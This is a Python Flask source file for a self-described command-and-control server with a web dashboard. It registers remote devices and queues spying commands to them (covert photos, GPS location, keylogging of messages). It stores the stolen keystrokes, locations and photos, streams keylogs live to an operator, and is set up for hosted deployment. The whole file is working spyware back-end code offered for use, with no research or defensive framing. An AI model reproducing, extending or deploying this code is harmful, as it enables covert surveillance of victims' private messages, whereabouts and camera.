"""
Professional C2 Server with Web Dashboard
Control devices: Take Photos, Get Location, Keylog Messages
"""

from flask import Flask, request, jsonify, render_template, redirect, url_for, session
from flask_cors import CORS
from flask_socketio import SocketIO, emit
import uuid
from datetime import datetime, timedelta
import logging
import json
import os
from functools import wraps

app = Flask(__name__)

# Simple secret key - works fine on Render
app.config['SECRET_KEY'] = 'c2-server-secret-key-for-render'
app.config['SESSION_COOKIE_SAMESITE'] = 'Lax'
app.config['SESSION_COOKIE_SECURE'] = False  # Set to True if using HTTPS

# Allow CORS for all origins
CORS(app, origins="*", supports_credentials=True)

# Configure SocketIO without eventlet
socketio = SocketIO(app, 
                   cors_allowed_origins="*",
                   logger=True,
                   ping_timeout=60,
                   ping_interval=25,
                   async_mode='threading')  # Use threading mode instead of eventlet

# Configure logging
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

# ============================================
# DATA STORAGE WITH FILE PERSISTENCE
# ============================================

DATA_DIR = 'data'
if not os.path.exists(DATA_DIR):
    os.makedirs(DATA_DIR)

DEVICES_FILE = os.path.join(DATA_DIR, 'devices.json')
COMMANDS_FILE = os.path.join(DATA_DIR, 'commands.json')
RESULTS_FILE = os.path.join(DATA_DIR, 'results.json')
KEYLOGS_FILE = os.path.join(DATA_DIR, 'keylogs.json')
LOCATIONS_FILE = os.path.join(DATA_DIR, 'locations.json')
PHOTOS_FILE = os.path.join(DATA_DIR, 'photos.json')

def load_data(filename, default):
    """Load data from JSON file"""
    try:
        if os.path.exists(filename):
            with open(filename, 'r') as f:
                return json.load(f)
    except Exception as e:
        logger.error(f"Error loading {filename}: {e}")
    return default

def save_data(filename, data):
    """Save data to JSON file"""
    try:
        with open(filename, 'w') as f:
            json.dump(data, f, indent=2)
    except Exception as e:
        logger.error(f"Error saving {filename}: {e}")

# Load data at startup
devices = load_data(DEVICES_FILE, {})
commands = load_data(COMMANDS_FILE, {})
results = load_data(RESULTS_FILE, {})
keylogs = load_data(KEYLOGS_FILE, {})
locations = load_data(LOCATIONS_FILE, {})
photos = load_data(PHOTOS_FILE, {})

logger.info(f"📊 Loaded data: {len(devices)} devices, {len(commands)} commands")

# Simple admin authentication
ADMIN_USERNAME = 'admin'
ADMIN_PASSWORD = 'c2control2026'

# ============================================
# AUTHENTICATION DECORATOR
# ============================================

def login_required(f):
    @wraps(f)
    def decorated_function(*args, **kwargs):
        if 'logged_in' not in session:
            return redirect(url_for('login'))
        return f(*args, **kwargs)
    return decorated_function

# ============================================
# WEB DASHBOARD ROUTES
# ============================================

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        if request.form['username'] == ADMIN_USERNAME and request.form['password'] == ADMIN_PASSWORD:
            session['logged_in'] = True
            session.permanent = True  # Keep session alive
            return redirect(url_for('dashboard'))
        else:
            return render_template('login.html', error='Invalid credentials')
    return render_template('login.html')

@app.route('/logout')
def logout():
    session.pop('logged_in', None)
    return redirect(url_for('login'))

@app.route('/dashboard')
@login_required
def dashboard():
    # Update device statuses
    five_min_ago = datetime.now() - timedelta(minutes=5)
    for device_id, device in devices.items():
        try:
            last_seen = datetime.fromisoformat(device['last_seen'])
            device['status'] = 'online' if last_seen > five_min_ago else 'offline'
        except:
            device['status'] = 'offline'
    
    return render_template('dashboard.html', 
                         devices=devices,
                         total_devices=len(devices),
                         total_commands=len(commands),
                         online_devices=sum(1 for d in devices.values() if d.get('status') == 'online'))

@app.route('/device/<device_id>')
@login_required
def device_detail(device_id):
    if device_id not in devices:
        return redirect(url_for('dashboard'))
    
    # Update device status
    five_min_ago = datetime.now() - timedelta(minutes=5)
    try:
        last_seen = datetime.fromisoformat(devices[device_id]['last_seen'])
        devices[device_id]['status'] = 'online' if last_seen > five_min_ago else 'offline'
    except:
        devices[device_id]['status'] = 'offline'
    
    device_commands = [cmd for cmd_id, cmd in commands.items() if cmd['device_id'] == device_id]
    device_results = {cmd_id: results.get(cmd_id) for cmd_id, cmd in commands.items() if cmd['device_id'] == device_id}
    device_keylogs = keylogs.get(device_id, [])
    device_locations = locations.get(device_id, [])
    device_photos = photos.get(device_id, [])
    
    return render_template('device.html',
                         device=devices[device_id],
                         commands=device_commands,
                         results=device_results,
                         keylogs=device_keylogs,
                         locations=device_locations,
                         photos=device_photos)

@app.route('/keylogs')
@login_required
def view_keylogs():
    all_keylogs = []
    for device_id, logs in keylogs.items():
        for log in logs:
            log_copy = log.copy()
            log_copy['device_name'] = devices.get(device_id, {}).get('name', 'Unknown')
            log_copy['device_id'] = device_id
            all_keylogs.append(log_copy)
    
    all_keylogs.sort(key=lambda x: x.get('timestamp', ''), reverse=True)
    return render_template('keylogs.html', keylogs=all_keylogs)

@app.route('/keylogs/live')
@login_required
def view_keylogs_live():
    return render_template('keylogs_live.html', devices=devices)

@app.route('/locations')
@login_required
def view_locations():
    all_locations = []
    for device_id, locs in locations.items():
        for loc in locs:
            loc['device_name'] = devices.get(device_id, {}).get('name', 'Unknown')
            loc['device_id'] = device_id
            all_locations.append(loc)
    
    all_locations.sort(key=lambda x: x.get('timestamp', ''), reverse=True)
    return render_template('locations.html', locations=all_locations)

@app.route('/photos')
@login_required
def view_photos():
    all_photos = []
    for device_id, imgs in photos.items():
        for img in imgs:
            img['device_name'] = devices.get(device_id, {}).get('name', 'Unknown')
            img['device_id'] = device_id
            all_photos.append(img)
    
    all_photos.sort(key=lambda x: x.get('timestamp', ''), reverse=True)
    return render_template('photos.html', photos=all_photos)

# ============================================
# API ENDPOINTS
# ============================================

@app.route('/')
def home():
    # Get the base URL for the server
    base_url = request.host_url.rstrip('/')
    
    return jsonify({
        'server': 'C2 Server Running',
        'status': 'active',
        'version': '2.0',
        'host': base_url,
        'devices_online': len(devices),
        'endpoints': {
            'register': f'{base_url}/api/register',
            'send_command': f'{base_url}/api/command/<device_id>',
            'poll': f'{base_url}/api/poll/<device_id>',
            'result': f'{base_url}/api/result/<command_id>',
            'get_result': f'{base_url}/api/result/<command_id>',
            'heartbeat': f'{base_url}/api/heartbeat/<device_id>',
            'upload_keylog': f'{base_url}/api/keylog/<device_id>',
            'upload_location': f'{base_url}/api/location/<device_id>',
            'upload_photo': f'{base_url}/api/photo/<device_id>',
            'devices': f'{base_url}/api/devices'
        }
    })

@app.route('/api/register', methods=['POST'])
def register_device():
    data = request.get_json() or {}
    
    device_id = str(uuid.uuid4())[:8]
    
    devices[device_id] = {
        'device_id': device_id,
        'name': data.get('name', 'Unknown Device'),
        'type': data.get('type', 'android'),
        'model': data.get('model', 'unknown'),
        'os': data.get('os', 'unknown'),
        'registered': datetime.now().isoformat(),
        'last_seen': datetime.now().isoformat(),
        'status': 'online',
        'commands_received': 0,
        'commands_completed': 0
    }
    
    if device_id not in keylogs:
        keylogs[device_id] = []
    if device_id not in locations:
        locations[device_id] = []
    if device_id not in photos:
        photos[device_id] = []
    
    # Save to file
    save_data(DEVICES_FILE, devices)
    save_data(KEYLOGS_FILE, keylogs)
    save_data(LOCATIONS_FILE, locations)
    save_data(PHOTOS_FILE, photos)
    
    logger.info(f"✅ Device registered: {device_id} - {devices[device_id]['name']}")
    
    return jsonify({
        'success': True,
        'device_id': device_id,
        'message': 'Device registered successfully'
    }), 201

@app.route('/api/heartbeat/<device_id>', methods=['POST'])
def device_heartbeat(device_id):
    if device_id in devices:
        devices[device_id]['last_seen'] = datetime.now().isoformat()
        devices[device_id]['status'] = 'online'
        
        # Save device update
        save_data(DEVICES_FILE, devices)
        
        pending = []
        for cmd_id, cmd in commands.items():
            if cmd['device_id'] == device_id and cmd['status'] == 'pending':
                pending.append({
                    'command_id': cmd_id,
                    'command': cmd['command'],
                    'params': cmd['params']
                })
        
        return jsonify({
            'success': True,
            'pending_commands': len(pending),
            'commands': pending
        })
    
    return jsonify({'error': 'Device not found'}), 404

@app.route('/api/command/<device_id>', methods=['POST'])
def send_command(device_id):
    if device_id not in devices:
        return jsonify({'error': 'Device not found'}), 404
    
    data = request.get_json()
    command = data.get('command')
    
    valid_commands = ['take_photo', 'get_location', 'start_keylog', 'stop_keylog', 'get_keylogs', 'ping']
    if command not in valid_commands:
        return jsonify({'error': f'Invalid command. Valid: {valid_commands}'}), 400
    
    command_id = str(uuid.uuid4())[:8]
    commands[command_id] = {
        'command_id': command_id,
        'device_id': device_id,
        'command': command,
        'params': data.get('params', {}),
        'status': 'pending',
        'sent_at': datetime.now().isoformat(),
        'source': data.get('source', 'api')
    }
    
    devices[device_id]['commands_received'] += 1
    
    # Save to files
    save_data(COMMANDS_FILE, commands)
    save_data(DEVICES_FILE, devices)
    
    logger.info(f"📤 Command sent to {device_id}: {command}")
    
    return jsonify({
        'success': True,
        'command_id': command_id,
        'status': 'queued'
    })

@app.route('/api/poll/<device_id>', methods=['GET'])
def poll_commands(device_id):
    if device_id in devices:
        devices[device_id]['last_seen'] = datetime.now().isoformat()
        devices[device_id]['status'] = 'online'
        save_data(DEVICES_FILE, devices)
    
    pending = []
    for cmd_id, cmd in commands.items():
        if cmd['device_id'] == device_id and cmd['status'] == 'pending':
            pending.append({
                'command_id': cmd_id,
                'command': cmd['command'],
                'params': cmd['params']
            })
    
    return jsonify({
        'device_id': device_id,
        'commands': pending,
        'count': len(pending)
    })

@app.route('/api/result/<command_id>', methods=['POST'])
def submit_result(command_id):
    if command_id not in commands:
        return jsonify({'error': 'Command not found'}), 404
    
    data = request.get_json()
    
    commands[command_id]['status'] = 'completed'
    commands[command_id]['completed_at'] = datetime.now().isoformat()
    
    results[command_id] = {
        'command_id': command_id,
        'result': data,
        'received_at': datetime.now().isoformat()
    }
    
    device_id = commands[command_id]['device_id']
    if device_id in devices:
        devices[device_id]['commands_completed'] += 1
    
    # Save to files
    save_data(COMMANDS_FILE, commands)
    save_data(RESULTS_FILE, results)
    save_data(DEVICES_FILE, devices)
    
    logger.info(f"📥 Result received for command {command_id}")
    
    return jsonify({'success': True, 'message': 'Result received'})

@app.route('/api/result/<command_id>', methods=['GET'])
def get_result(command_id):
    if command_id not in results:
        return jsonify({'error': 'Result not found'}), 404
    
    result_data = results.get(command_id, {})
    
    return jsonify({
        'success': True,
        'command_id': command_id,
        'result': result_data.get('result'),
        'received_at': result_data.get('received_at')
    })

# ============================================
# DATA UPLOADS
# ============================================

@app.route('/api/keylog/<device_id>', methods=['POST'])
def upload_keylog(device_id):
    if device_id not in devices:
        return jsonify({'error': 'Device not found'}), 404
    
    data = request.get_json()
    
    print(f"\n🔑 KEYLOG RECEIVED FROM: {device_id}")
    print(f"📊 Data: {json.dumps(data, indent=2)}")
    
    keylog_entry = {
        'id': str(uuid.uuid4())[:8],
        'device_id': device_id,
        'data': data.get('data', []),
        'timestamp': datetime.now().isoformat(),
        'app': data.get('app', 'unknown'),
        'count': len(data.get('data', []))
    }
    
    if device_id not in keylogs:
        keylogs[device_id] = []
    
    keylogs[device_id].append(keylog_entry)
    
    # Save to file
    save_data(KEYLOGS_FILE, keylogs)
    
    logger.info(f"🔑 Keylog stored from {device_id}: {keylog_entry['count']} entries")
    
    # Emit live update to all connected clients
    socketio.emit('new_keylog', {
        'device_id': device_id,
        'device_name': devices[device_id]['name'],
        'data': data.get('data', []),
        'timestamp': datetime.now().isoformat()
    })
    
    return jsonify({'success': True, 'message': 'Keylog data stored'})

@app.route('/api/location/<device_id>', methods=['POST'])
def upload_location(device_id):
    if device_id not in devices:
        return jsonify({'error': 'Device not found'}), 404
    
    data = request.get_json()
    
    location_entry = {
        'id': str(uuid.uuid4())[:8],
        'device_id': device_id,
        'lat': data.get('lat'),
        'lng': data.get('lng'),
        'accuracy': data.get('accuracy'),
        'altitude': data.get('altitude'),
        'speed': data.get('speed'),
        'timestamp': datetime.now().isoformat()
    }
    
    if device_id not in locations:
        locations[device_id] = []
    
    locations[device_id].append(location_entry)
    
    # Save to file
    save_data(LOCATIONS_FILE, locations)
    
    logger.info(f"📍 Location received from {device_id}")
    
    return jsonify({'success': True, 'message': 'Location stored'})

@app.route('/api/photo/<device_id>', methods=['POST'])
def upload_photo(device_id):
    if device_id not in devices:
        return jsonify({'error': 'Device not found'}), 404
    
    data = request.get_json()
    
    photo_entry = {
        'id': str(uuid.uuid4())[:8],
        'device_id': device_id,
        'url': data.get('url'),
        'thumbnail': data.get('thumbnail'),
        'size': data.get('size'),
        'camera': data.get('camera', 'back'),
        'timestamp': datetime.now().isoformat()
    }
    
    if device_id not in photos:
        photos[device_id] = []
    
    photos[device_id].append(photo_entry)
    
    # Save to file
    save_data(PHOTOS_FILE, photos)
    
    logger.info(f"📸 Photo received from {device_id}")
    
    return jsonify({'success': True, 'message': 'Photo metadata stored'})

@app.route('/api/devices', methods=['GET'])
def list_devices():
    five_min_ago = datetime.now() - timedelta(minutes=5)
    
    device_list = []
    for device_id, info in devices.items():
        try:
            last_seen = datetime.fromisoformat(info['last_seen'])
            status = 'online' if last_seen > five_min_ago else 'offline'
        except:
            status = 'offline'
        
        device_list.append({
            'device_id': device_id,
            'name': info['name'],
            'type': info['type'],
            'last_seen': info['last_seen'],
            'status': status,
            'commands': info['commands_received']
        })
    
    return jsonify({
        'total': len(device_list),
        'devices': device_list
    })

# ============================================
# WebSocket events
# ============================================

@socketio.on('connect')
def handle_connect():
    print('Client connected to live feed')

@socketio.on('disconnect')
def handle_disconnect():
    print('Client disconnected from live feed')

# ============================================
# For Render deployment
# ============================================

if __name__ == '__main__':
    print("""
    ╔══════════════════════════════════════════╗
    ║     PROFESSIONAL C2 CONTROL SERVER       ║
    ║         Version 2.0 - 2026               ║
    ║         Deployed on RENDER               ║
    ╚══════════════════════════════════════════╝
    """)
    
    # Get port from environment variable
    port = int(os.environ.get('PORT', 5000))
    
    # Create templates folder if it doesn't exist
    if not os.path.exists('templates'):
        os.makedirs('templates')
        print("📁 Created templates folder - add your HTML files here!")
    
    # Create data directory
    if not os.path.exists('data'):
        os.makedirs('data')
        print("📁 Created data folder for persistent storage")
    
    print(f"🚀 Server starting on port {port}")
    print(f"🌐 Your C2 server is available at: {request.host_url if 'request' in dir() else 'https://your-app.onrender.com'}")
    print(f"📊 Loaded {len(devices)} devices from storage")
    
    # Run with SocketIO in threading mode
    socketio.run(app, 
                host='0.0.0.0', 
                port=port,
                debug=False,
                allow_unsafe_werkzeug=True)